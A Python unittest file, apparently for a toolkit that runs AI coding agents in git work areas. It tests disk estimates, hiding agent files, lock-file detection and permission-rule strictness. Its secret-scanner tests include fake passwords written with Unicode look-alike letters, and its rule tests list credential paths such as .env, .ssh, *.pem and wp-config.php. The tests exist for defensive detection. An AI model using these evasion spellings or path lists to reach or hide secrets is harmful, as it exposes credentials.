    def test_a_double_star_on_a_wide_tree_is_cut_at_the_most_entries_it_reads(self):
        d, root = project({'package.json': json.dumps({'workspaces': ['**']}), **{'a/%d/x' % i: '' for i in range(30)}})
        with d, mock.patch.object(testsfound, 'MEMBERS', 5):
            self.assertLessEqual(len(testsfound.folders(root, ['**'])), 5)


class AFoldedLetterIsReadAsTheOldPassReadIt(unittest.TestCase):
    def test_letters_that_fold_to_ascii_ones_open_the_gate_as_before(self):
        for text in (
            'pa\u017f' + 'sword = "abcd' + '1234efgh"',  # a long s
            'api_\u212a' + 'ey: "abcd1234efgh"',  # the Kelvin sign
            'aw\u017f_secret_access_key = ' + 'A' * 40,
            '\u017fecret_key = "abc12345xyz"',
            'to\u212aen = abcd1234efgh5678',
            'DB_PA\u017f\u017fWORD=Sup3rS3cretValue!',
        ):
            data = text.encode()
            old = bool(leaving.value_secret(text))
            self.assertEqual(bool(lookscan.holds(data)), old, text)
        self.assertTrue(
            lookscan.holds(('pa\u017f' + 'sword = "abcd' + '1234efgh"').encode())
        )  # found, as the old pass found it


class TwoLockFilesAndOneForBunAreSaid(unittest.TestCase):
    def test_two_package_managers_are_said_with_the_one_used_and_bun_is_read_and_said(self):
        two = dict(PNPM, **{'yarn.lock': ''})
        d, root = project(two)
        with d:
            gates = wizard.find_gates(root)
            said = testsfound.locks_said(root, gates)
        self.assertEqual(gates[0]['cmd'], 'pnpm test')
        two_said = (
            "I found lock files of two package managers (pnpm and yarn) in the project's top folder: I use pnpm: "
        )
        self.assertEqual(said, [two_said + 'ask an engineer if that is wrong.'])
        bun = {k: v for k, v in PNPM.items() if k != 'pnpm-lock.yaml'}
        d, root = project(dict(bun, **{'bun.lockb': ''}))
        with d:
            gates = wizard.find_gates(root)
            said = testsfound.locks_said(root, gates)
        self.assertEqual(gates[0]['cmd'], 'bun run test')
        self.assertIn('uses bun', said[0])


class WhatTheNewHomeAndThePracticeWalkDidNotReadIsSaidToo(unittest.TestCase):
    def test_both_say_the_files_they_did_not_read_and_the_walk_does_not_pass_a_none_found(self):
        from chatstart import practice

        d, root = project({'a.ts': 'x = 1\n', 'logo.png': b'\x89PNG\0\0aa'})
        with d:
            fake = mock.Mock(root=root)
            status, said = practice.secret_refused(fake)
        self.assertEqual(status, practice.NOT)
        self.assertIn('1 not plain text', said)
        self.assertIn('I do not know whether those hold any', said)


READS = "import os; print(len(open(os.environ['FACTORY_DEPLOY_NAMES_FILE']).read().split()))"


class AListThatGrowsWithTheProjectNeverTravelsInTheEnvironment(unittest.TestCase):
    def test_a_thousand_long_names_start_a_real_child_through_the_kits_own_launch(self):
        import os
        import sys

        from analysis import model

        from fake import CFG
        from sfk import agents

        names = ['file:scripts/%s/%s.sh' % ('d' * 70, 'x' * 70) + str(i) for i in range(1000)]
        self.assertGreater(len('\n'.join(names)), 131072)  # one string of the environment may not be longer than that
        cfg = json.loads(json.dumps(CFG))
        for side in cfg['models']:
            cfg['models'][side] = {
                'family': 'scripted',
                'runtime': 'command',
                'command': [sys.executable, '-c', READS, '{prompt_file}'],
                'prompt': 'file',
            }
        folder = Path(tempfile.mkdtemp())
        seen = {}
        real = agents.safety_env

        def safety(*a, **k):
            seen.update(real(*a, **k))
            return seen

        env = {'FACTORY_BUILDER_TOKEN': 'b', 'FACTORY_REVIEWER_TOKEN': 'r', 'FACTORY_MERGER_TOKEN': 'm'}
        with (
            mock.patch.dict(os.environ, env),
            mock.patch.object(agents.freshstart.runsigns, 'named_why', lambda *a: names),
        ):
            with mock.patch.object(agents, 'safety_env', safety):
                run = model.asker(agents.launch, cfg, 'spec_writer', folder)
                self.assertEqual(run('hello').strip(), '1000')  # the child started, and read the list from its file
        self.assertTrue(all(len(v) < 4096 for v in seen.values()))  # nothing that grows is in the environment
        self.assertTrue(hiding.is_list(seen['FACTORY_DEPLOY_NAMES_FILE']))  # and the guard keeps it from agents


class TheProofThatFilesAreHiddenChecksNothingOut(unittest.TestCase):
    def test_git_is_asked_what_a_work_area_would_hold_and_no_file_is_written(self):
        files = {'.claude/s%d/f.md' % i: 'x\n' for i in range(30)}
        files.update({'src/a%d.ts' % i: 'x\n' for i in range(200)})
        files['docs/CLAUDE.md'] = 'x\n'
        d, root = committed(files)
        with d:
            every = sorted(f for f in files if f.startswith('.claude/') or f.endswith('CLAUDE.md'))
            hidden = hiding.files(
                root, {'agent_surfaces': surfaces.folded(every), 'surface_choice': 'hidden'}, 'HEAD', git
            )
            calls = []

            def watching(cwd, *a, **k):
                calls.append(a)
                return git(cwd, *a, **k)

            self.assertEqual(copyroom.held(root, 'HEAD', hidden, watching), [])
            self.assertFalse([c for c in calls if c[0] in ('checkout', 'restore') or c[:2] == ('read-tree', '-mu')])
            self.assertEqual(copyroom.held(root, 'HEAD', hidden, git), [])
            with mock.patch.object(
                hiding, 'lines', lambda hidden: hidden.whole and ['!/.claude/']
            ):  # one path left out
                self.assertEqual(copyroom.held(root, 'HEAD', hidden, git), ['docs/CLAUDE.md'])
            with mock.patch.object(hiding, 'lines', lambda hidden: []):  # the whole list taken out: all are held
                self.assertEqual(len(copyroom.held(root, 'HEAD', hidden, git)), len(hidden))


class EveryFullCopySaysItsSizeAndRefusesWhenTheDiskIsTooSmall(unittest.TestCase):
    def test_the_grade_of_a_change_is_not_run_before_it_makes_its_work_tree_when_the_disk_is_short(self):
        from management import copyroom

        from sfk import mergejob

        d, root = committed({'a.txt': 'x' * 5000})
        with d, mock.patch.object(copyroom.shutil, 'disk_usage', lambda p: type('U', (), {'free': 1000})):
            head = git(root, 'rev-parse', 'HEAD').stdout.strip()
            with self.assertRaises(mergejob.gateprofile.NotRun) as c, mergejob.composed(root, head, head):
                pass  # not a change's fault: not run, never a refusal that fails the change
            self.assertIn('the checks machine has too little disk: it needs about ', str(c.exception))
            self.assertFalse([p for p in git(root, 'worktree', 'list').stdout.splitlines() if 'factory-grade' in p])

    def test_the_gate_proof_the_grade_and_the_new_home_use_one_check(self):
        from management import copyroom

        from sfk import gates

        d, root = committed({'a.txt': 'x' * 5000})
        said = []
        small = type('U', (), {'free': 3000})
        with d:
            self.assertEqual(copyroom.tracked_size(root), 8192)  # 5,000 bytes take two 4 KB blocks
            self.assertEqual(copyroom.tracked_size(root, block=512), 5120)
            with (
                mock.patch.object(copyroom.shutil, 'disk_usage', lambda p: small),
                self.assertRaises(FactoryError) as c,
            ):
                gates._copy(root, Path(tempfile.mkdtemp()) / 'x')
            self.assertIn('This copy needs about', str(c.exception))
            self.assertIn('nothing was made', str(c.exception))
            copyroom.room(5 * 2**20, root, 1, 'a test', said.append)
        self.assertRegex(
            said[0],
            r'The copy needs about 6 MB of free disk \(the files are 5 MB\); \d+ MB are free\. It is for a test\.',
        )


def budget_cfg():
    from fake import CFG

    return json.loads(json.dumps(CFG))


class SetUpMeasuresWhatOneWorkAreaTakesAndTheDiskSaysWhenItDoesNotFit(unittest.TestCase):
    def tree(self):
        mb = b'x' * 2**20
        files = {'data/a.bin': mb * 5, 'data/b.bin': mb * 5, '.claude/skills/big.bin': mb * 3, 'src/a.ts': b'x'}
        return committed(files)

    def test_the_numbers_are_measured_from_git_with_the_hidden_files_left_out_of_an_area(self):
        from management import copyroom

        d, root = self.tree()
        with d:
            cfg = {'agent_surfaces': ['.claude/'], 'surface_choice': 'hidden', 'parallel': 2, 'agent_budget': {}}
            whole, area = copyroom.measure(root, 'HEAD', cfg)
            self.assertEqual((whole // 2**20, area // 2**20), (13, 10))  # the hidden folder is not in an area
            one, card, team = copyroom.needs(cfg, root)
            self.assertEqual((one, card, team), (11, 2 * 11 + 14, 2 * 11 + 14))  # two areas and a grading copy
            lines, more = copyroom.advice(root, cfg)
            self.assertIn('takes about 11 MB', lines[0])
            self.assertIn("One card needs about 36 MB in all (the builder's area 11 MB, the review's 11 MB", lines[1])
            self.assertIn('and the grading copy of the whole project 14 MB)', lines[1])
            self.assertIn('2 agents at once need about 36 MB (2 areas and one grading copy)', lines[1])  # said by parts
            self.assertIn('a full work area of the project', lines[2])
            self.assertEqual(more, {})  # 4,096 MB hold one area: no setting is proposed
            lines, more = copyroom.advice(root, dict(cfg, agent_budget={'disk_mb': 8, 'cpus': 2.0}, agent_area='full'))
            self.assertIn('agent_budget.disk_mb is 8 MB, below one area: I propose 100 MB', lines[-1])
            self.assertEqual(more, {'agent_budget': {'disk_mb': 100, 'cpus': 2.0}})  # the owner's other keys are kept

    def test_doctor_and_status_say_when_one_area_is_above_the_setting_or_the_disk_is_short(self):
        from management import copyroom

        from sfk import budget

        d, root = self.tree()
        with d:
            cfg = dict(budget_cfg(), agent_surfaces=[], surface_choice='', parallel=2)
            cfg['agent_budget'] = {'disk_mb': 8, 'cpus': 1.0}
            cfg['agent_area'] = 'full'  # (in "auto" an area above the budget is cut to a part: nothing to warn of)
            said = copyroom.doctor_lines(cfg, root)
            self.assertIn('one work area of this project takes about 14 MB and agent_budget.disk_mb is 8 MB', said[0])
            with mock.patch.object(copyroom.shutil, 'disk_usage', lambda p: type('U', (), {'free': 20 * 2**20})):
                said = copyroom.doctor_lines(cfg, root)
            self.assertTrue(any('2 agent(s) at once need about' in x and '20 MB are free' in x for x in said), said)
            why = budget.capacity(cfg, budget.host(cfg, root))[2]
            self.assertIn('one work area is about 14 MB, above disk_mb (8 MB)', why)
            plain = budget_cfg()
            self.assertNotIn('above disk_mb', budget.capacity(plain, budget.host(plain, root))[2])

    def test_a_folder_listed_in_agent_surfaces_is_left_out_of_an_agents_work_area_whatever_it_holds(self):
        d, root = self.tree()
        with d:
            cfg = {'agent_surfaces': ['data/'], 'surface_choice': 'hidden'}
            hidden = hiding.files(root, cfg, 'HEAD', git)
            self.assertEqual(hidden, ['data/a.bin', 'data/b.bin'])
            work = Path(root).parent / (Path(root).name + '-area')
            hiding.add(root, work, 'HEAD', hidden, git)
            got = sorted(
                p.relative_to(work).as_posix() for p in work.rglob('*') if p.is_file() and '.git' not in p.parts
            )
            git(root, 'worktree', 'remove', '--force', str(work), check=False)
        self.assertEqual(got, ['.claude/skills/big.bin', 'src/a.ts'])


class TheListOfVerbNamesFailsClosedAsTheHiddenListDoes(unittest.TestCase):
    def test_a_missing_emptied_or_unreadable_file_is_a_list_that_cannot_be_read_not_an_empty_one(self):
        tmp = Path(tempfile.mkdtemp())
        self.assertEqual(hiding.names_in(None), [])  # the variable is not set: a launch that makes no such list
        self.assertEqual(hiding.names_in(str(tmp / 'missing.txt')), [hiding.CUT])
        (tmp / 'empty.txt').write_text('')
        self.assertEqual(hiding.names_in(str(tmp / 'empty.txt')), [hiding.CUT])  # emptied: damage, not "none"
        self.assertEqual(hiding.names_in(str(tmp)), [hiding.CUT])  # a folder
        path = hiding.write(tmp, [], 'verb-names.txt')
        self.assertEqual(Path(path).read_text(), hiding.NONE)
        self.assertEqual(hiding.names_in(path), [])  # an empty list written on purpose says so
        path = hiding.write(tmp, ['file:a.sh', 'make:ship'], 'verb-names.txt')
        self.assertEqual(hiding.names_in(path), ['file:a.sh', 'make:ship'])

    def test_the_guard_refuses_what_runs_a_script_by_name_when_the_list_cannot_be_read(self):
        from sfk import hook

        d, root = project({'package.json': json.dumps({'scripts': {'test': 'x'}})})
        tmp = Path(tempfile.mkdtemp())

        def ask(where):
            env = {'FACTORY_ROLE': 'builder', 'FACTORY_WORKTREE': str(root), 'FACTORY_ROOT': str(root)}
            ctx = hook.context(dict(env, FACTORY_DEPLOY_NAMES_FILE=where))
            return runsigns.refusal(['npm', 'test'], 'npm test', [], str(root), ctx)

        with d:
            self.assertIn('cannot be read', ask(str(tmp / 'deleted.txt')))
            self.assertIn('cannot be read', ask(hiding.write(tmp, [], 'x.txt').replace('x.txt', 'nothing.txt')))
            (tmp / 'empty.txt').write_text('')
            self.assertIn('cannot be read', ask(str(tmp / 'empty.txt')))
            self.assertEqual(ask(hiding.write(tmp, [], 'none.txt')), '')  # empty on purpose: nothing to refuse


class AnAgentsWorkAreaIsRefusedInOneSentenceBeforeItIsMade(unittest.TestCase):
    def test_a_work_area_that_cannot_fit_is_refused_before_git_starts_and_one_that_fits_is_made(self):
        d, root = committed({'a.txt': 'x' * 5000})
        cfg = {'main': 'main', 'agent_surfaces': [], 'surface_choice': ''}
        area = Path(root).parent / (Path(root).name + '-area')
        with d:
            with mock.patch.object(copyroom.shutil, 'disk_usage', lambda p: type('U', (), {'free': 0})):
                with self.assertRaises(FactoryError) as c:
                    hiding.make(root, cfg, area, 'HEAD', git)
            self.assertIn('This copy needs about', str(c.exception))
            self.assertFalse(area.exists())
            hiding.make(root, cfg, area, 'HEAD', git)
            self.assertTrue((area / 'a.txt').is_file())
            git(root, 'worktree', 'remove', '--force', str(area), check=False)


class TheDiskEstimateCountsBlocksNotBytes(unittest.TestCase):
    def test_fifteen_hundred_tiny_files_do_not_fit_a_small_disk_though_their_bytes_do(self):
        d, root = committed({'f%d.txt' % i: 'x' * 10 for i in range(1500)})
        cfg = {'main': 'main', 'agent_surfaces': [], 'surface_choice': ''}
        area = Path(root).parent / (Path(root).name + '-tiny')
        small = type('U', (), {'free': 3 * 2**20})  # three megabytes: 15,000 bytes of files, 6 MB of blocks
        with d, mock.patch.object(copyroom.shutil, 'disk_usage', lambda p: small):
            self.assertEqual(copyroom.tracked_size(root, block=4096), 1500 * 4096)
            with self.assertRaises(FactoryError) as c:
                hiding.make(root, cfg, area, 'HEAD', git)
        self.assertIn(
            'This copy needs about 6 MB of free disk (the files are 5 MB) and 3 MB are free', str(c.exception)
        )
        self.assertFalse(area.exists())

    def test_the_disk_asked_is_the_one_the_area_is_written_on_not_the_projects(self):
        d, root = committed({'a.txt': 'x' * 5000})
        cfg = {'main': 'main', 'agent_surfaces': [], 'surface_choice': ''}
        tight = Path(tempfile.mkdtemp()).resolve() / 'tight'  # by its real name: the kit asks the disk of that
        tight.mkdir()
        asked = []

        def disk(path):
            asked.append(str(path))
            return type('U', (), {'free': 0 if str(path).startswith(str(tight)) else 10**12})

        with d, mock.patch.object(copyroom.shutil, 'disk_usage', disk):
            with self.assertRaises(FactoryError):
                hiding.make(root, cfg, tight / 'area' / 'here', 'HEAD', git)  # the folders above are not made yet
        self.assertEqual(asked, [str(tight)])  # the nearest folder that exists, where the area would be written

    def test_the_block_is_the_one_of_the_disk_the_area_is_written_on_and_an_empty_file_takes_one(self):
        self.assertEqual(copyroom.blocks(0, 4096), 4096)
        self.assertEqual(copyroom.blocks(4097, 4096), 8192)
        self.assertEqual(copyroom.blocks(5000, 512), 5120)
        self.assertEqual(
            copyroom.block_of(Path(tempfile.gettempdir()) / 'not' / 'made' / 'yet'), copyroom.block_of('/tmp')
        )


class AFileNamedWithALineBreakCannotBeHidden(unittest.TestCase):
    def test_it_is_refused_by_name_and_not_split_into_two_wrong_lines(self):
        d, root = committed({'.claude/a\nb.md': 'x\n', '.claude/ok.md': 'x\n'})
        cfg = {'agent_surfaces': ['.claude/'], 'surface_choice': 'hidden'}
        with d, self.assertRaises(FactoryError) as c:
            hiding.files(root, cfg, 'HEAD', git)
        self.assertIn("'.claude/a\\nb.md' has a line break in its name, so it cannot be hidden", str(c.exception))


if __name__ == '__main__':
    unittest.main()


class AWorkflowsServicesAreTheNamesUnderItsServicesBlockOnly(unittest.TestCase):
    def test_a_workflows_strategy_env_and_steps_are_not_services_and_postgres_is(self):
        from projectasks import projectqs

        text = (
            'jobs:\n  test:\n    strategy:\n      matrix:\n        node: [18, 20]\n    env:\n      CI: 1\n'
            '    services:\n      postgres:\n        image: postgres:16\n        env:\n          POSTGRES_USER: u\n'
            '      keycloak:\n        image: keycloak\n    steps:\n      - uses: actions/checkout@v4\n'
        )
        self.assertEqual(projectqs.block_services(text), ['postgres', 'keycloak'])
        d, root = project({'.github/workflows/ci.yml': text})
        with d:
            self.assertEqual(projectqs.services(root), ['postgres', 'keycloak'])


class TheCopyLineIsSaidOncePerPass(unittest.TestCase):
    def test_the_same_place_the_same_numbers_and_the_same_use_are_said_once(self):
        said = []
        with tempfile.TemporaryDirectory() as t:
            for _ in range(3):
                copyroom.room(3 * 2**20, t, 1, 'a test of the line said once', said.append)
            copyroom.room(4 * 2**20, t, 1, 'a test of the line said once', said.append)
        self.assertEqual(len(said), 2)


class TheWholeListOfHiddenFilesIsWrittenUnderTheProjectAfterTheYes(unittest.TestCase):
    def test_the_answers_carry_the_list_and_the_sentence_names_the_file_under_factory(self):
        every = ['.claude/a%d.md' % i for i in range(30)] + ['AGENTS.md']
        said = surfaces.shown(surfaces.folded(every), len(every))
        self.assertIn('.factory/hidden-files.txt', said)
        self.assertNotIn('/tmp', said)


class TheDeploySignScanThatHitItsCapIsReadOnceForOneTip(unittest.TestCase):
    def test_a_second_ask_for_the_same_commit_does_not_read_the_files_again(self):
        from freshstart import deploysigns, signscan

        d, root = committed({'deploy/r%d.sh' % i: 'kubectl apply -f x\n' for i in range(6)})
        bare = Path(tempfile.mkdtemp()) / 'origin.git'  # a project with an origin: the scan is of the origin's commit
        git(root, 'init', '-q', '--bare', str(bare))
        git(root, 'remote', 'add', 'origin', str(bare))
        git(root, 'push', '-q', 'origin', 'HEAD:main')
        git(root, 'fetch', '-q', 'origin')
        with (
            d,
            mock.patch.object(deploysigns, 'MAX', 2),
            mock.patch.object(signscan, '_listed', wraps=signscan._listed) as listed,
        ):
            signscan.CACHE[:] = []
            first = signscan.signs(root)
            again = signscan.signs(root)
        self.assertEqual(first, again)
        self.assertTrue(any('more files were left' in x for x in first), first)
        self.assertEqual(listed.call_count, 1)


class AFileNamedLikeACredentialFileIsFoundByItsNameAndAParameterIsNot(unittest.TestCase):
    def test_the_one_rule_decides(self):
        d, root = project({'.env': 'HELLO=1\n', 'a/cfg.ts': 'function f(token: string, pass' + 'word: string) {}\n'})
        with d:
            lk = lookscan.look(root, over=5000000)
        self.assertEqual(lk.found, ['.env'])


class AnAllowRuleWithAWildcardOrAPathToACredentialIsStrict(unittest.TestCase):
    def test_only_exact_commands_and_plain_paths_are_narrow(self):
        for rule in ('Bash(git diff:*)', 'Bash(go test:*)', 'Bash(git status *)', 'Bash(npm test*)', 'Bash(ls:*)'):
            self.assertFalse(ownsettings.narrow(rule), rule)
        for rule in ('Bash(git status:*)', 'Bash(git diff)', 'Bash(ls)', 'Bash(npm test)'):
            self.assertTrue(ownsettings.narrow(rule), rule)
        for rule in (
            'Read(.env)',
            'Read(.git/**)',
            'Glob(**)',
            'Read(src/.ssh/x)',
            'Read(src\\..\\x)',
            'Read(a/*.pem)',
        ):
            self.assertFalse(ownsettings.narrow(rule), rule)
        for rule in ('Read(src/**)', 'Grep(**/*.ts)', 'Read(docs/a.md)'):
            self.assertTrue(ownsettings.narrow(rule), rule)

    def test_a_path_through_a_link_that_leads_outside_the_project_is_strict(self):
        with tempfile.TemporaryDirectory() as t:
            root = Path(t) / 'p'
            (root / 'src').mkdir(parents=True)
            (root / 'out').symlink_to(t)
            (root / 'src' / 'in').symlink_to(root / 'src')
            self.assertFalse(ownsettings.narrow('Read(out/x)', root))
            self.assertTrue(ownsettings.narrow('Read(src/in/x)', root))

    def test_an_environment_value_that_is_empty_or_a_dot_is_strict(self):
        for v in ('', '.', '..'):
            items = ownsettings.settings_items({'env': {'TZ': v}})
            self.assertEqual([i[0] for i in items], ['env'], v)
        self.assertEqual(ownsettings.settings_items({'env': {'TZ': 'UTC'}}), [])


class ALinkBelowAWildcardAndACommonCredentialNameAreStrict(unittest.TestCase):
    def test_a_tracked_link_under_the_fixed_front_of_a_wildcard_rule_that_leads_outside_is_strict(self):
        d, root = committed({'docs/a.md': 'x\n', 'src/b.ts': 'x\n'})
        with d:
            self.assertTrue(ownsettings.narrow('Read(docs/**)', root))
            (Path(root) / 'docs' / 'up').symlink_to('../..')
            git(root, 'add', '-A')
            git(root, 'commit', '-q', '-m', 'a link')
            self.assertFalse(ownsettings.narrow('Read(docs/**)', root))
            self.assertTrue(ownsettings.narrow('Read(src/**)', root))

    def test_names_and_folders_that_commonly_hold_a_secret_are_strict(self):
        for path in (
            '.npmrc', '*.env', '**/*.env', 'prod.env', '*.tfvars', 'secrets.yml', 'secrets*', 'database.yml',
            'wp-config.php', 'secrets/a.txt', 'keys/**', 'certs/x', '.secrets/x', 'private/x', 'credentials/x',
            'vault/x', 'ssl/x', 'tls/x', 'config/*.pem',
        ):  # fmt: skip
            self.assertFalse(ownsettings.narrow('Read(%s)' % path), path)
        for path in ('src/**', 'docs/a.md', '**/*.ts', 'src/*.py', 'src/keyboard.ts'):
            self.assertTrue(ownsettings.narrow('Read(%s)' % path), path)
